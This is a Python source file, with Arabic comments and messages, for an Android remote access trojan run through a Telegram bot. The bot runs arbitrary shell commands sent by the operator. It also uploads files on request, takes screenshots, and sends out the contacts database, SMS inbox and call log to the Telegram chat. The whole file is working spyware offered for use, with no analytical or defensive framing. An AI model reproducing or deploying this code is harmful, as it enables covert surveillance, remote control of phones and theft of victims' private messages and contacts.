import os, sys, time, requests, subprocess, shutil, threading, json, platform
from datetime import datetime
import random, urllib.request

# ==================== التشفير معطل (للتوافق مع APK) ====================
KEY = None
cipher = None
def encrypt_file(path): return None
def decrypt_file(path): return None

# ==================== قراءة التوكن ====================
try:
    from config import BOT_TOKEN, CHAT_ID, ADMIN_IDS
except:
    BOT_TOKEN = os.environ.get('BOT_TOKEN')
    CHAT_ID = os.environ.get('CHAT_ID')
    ADMIN_IDS = [CHAT_ID]

if not BOT_TOKEN or not CHAT_ID:
    print("Error: BOT_TOKEN or CHAT_ID missing")
    sys.exit(1)

BASE = f"https://api.telegram.org/bot{BOT_TOKEN}"
LAST_UPDATE = 0

def send(txt, parse='Markdown'):
    try:
        requests.post(f"{BASE}/sendMessage", data={"chat_id": CHAT_ID, "text": txt, "parse_mode": parse}, timeout=10)
    except: pass

def send_file(path, cap=""):
    try:
        with open(path, 'rb') as f:
            requests.post(f"{BASE}/sendDocument", files={'document': f}, data={"chat_id": CHAT_ID, "caption": cap}, timeout=30)
    except: pass

def execute(cmd, timeout=20):
    try:
        res = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout)
        out = (res.stdout + res.stderr).strip()
        if not out: out = "(لا يوجد مخرجات)"
        if len(out) > 4000: out = out[:4000] + "\n...مُقْتَطَع"
        return out
    except Exception as e:
        return f"[!] خطأ: {e}"

def take_screenshot():
    try:
        os.system("screencap -p /sdcard/s.png")
        if os.path.exists("/sdcard/s.png"):
            return "/sdcard/s.png"
        return None
    except: return None

def listen():
    global LAST_UPDATE
    while True:
        try:
            url = f"{BASE}/getUpdates?offset={LAST_UPDATE+1}&timeout=5"
            r = requests.get(url, timeout=10).json()
            if r.get('ok') and r.get('result'):
                for u in r['result']:
                    LAST_UPDATE = u['update_id']
                    msg = u.get('message')
                    if not msg or str(msg.get('chat',{}).get('id')) != str(CHAT_ID):
                        continue
                    txt = msg.get('text', '')
                    doc = msg.get('document')

                    # ===== استقبال الملفات =====
                    if doc:
                        file_id = doc['file_id']
                        file_name = doc.get('file_name', 'unknown.bin')
                        file_info = requests.get(f"{BASE}/getFile?file_id={file_id}").json()
                        file_path = file_info['result']['file_path']
                        down_url = f"https://api.telegram.org/file/bot{BOT_TOKEN}/{file_path}"
                        content = requests.get(down_url).content
                        save_as = f"/sdcard/{file_name}"
                        with open(save_as, 'wb') as f: f.write(content)
                        send(f"✅ تم تحميل الملف `{file_name}` إلى `/sdcard/`")
                        continue

                    # ===== الأوامر =====
                    if txt.startswith('/run'):
                        threading.Thread(target=lambda: send(execute(txt[5:].strip())), daemon=True).start()
                    
                    elif txt.startswith('/dl'):
                        path = txt[4:].strip()
                        if os.path.exists(path) and os.path.isfile(path):
                            send_file(path, f"📂 {path}")
                        else: send(f"الملف {path} غير موجود")
                    
                    elif txt == '/contacts':
                        try:
                            shutil.copy("/data/data/com.android.providers.contacts/databases/contacts2.db", "/sdcard/contacts.db")
                            send_file("/sdcard/contacts.db", "📇 جهات الاتصال")
                            os.remove("/sdcard/contacts.db")
                        except: send("فشل سحب جهات الاتصال")
                    
                    elif txt == '/sms':
                        send(execute("content query --uri content://sms/inbox --projection address,body,date | head -20"))
                    
                    elif txt == '/calls':
                        send(execute("content query --uri content://call_log/calls --projection number,type,date | head -20"))
                    
                    elif txt == '/ss':
                        path = take_screenshot()
                        if path and os.path.exists(path):
                            send_file(path, "🖼️ لقطة شاشة")
                            os.remove(path)
                        else: send("فشل التقاط الشاشة")
                    
                    elif txt == '/info':
                        send(f"📱 *معلومات الهاتف*\nالوقت: {datetime.now()}\nالمسار: {os.getcwd()}")
                    
                    elif txt == '/help':
                        send("📜 *الأوامر:*\n/run <أمر>\n/dl <مسار>\n/contacts\n/sms\n/calls\n/ss\n/info\n\n📤 أرسل أي ملف لتحميله")
        
        except Exception as e:
            time.sleep(2)
        time.sleep(1)

if __name__ == "__main__":
    send("☠️ *تَمَّ تَفْعِيلُ الْجُنْدِيِّ الإِلَهِيِّ V2* ☠️\n📡 جاهز لأوامرك، أرسل /help")
    listen()
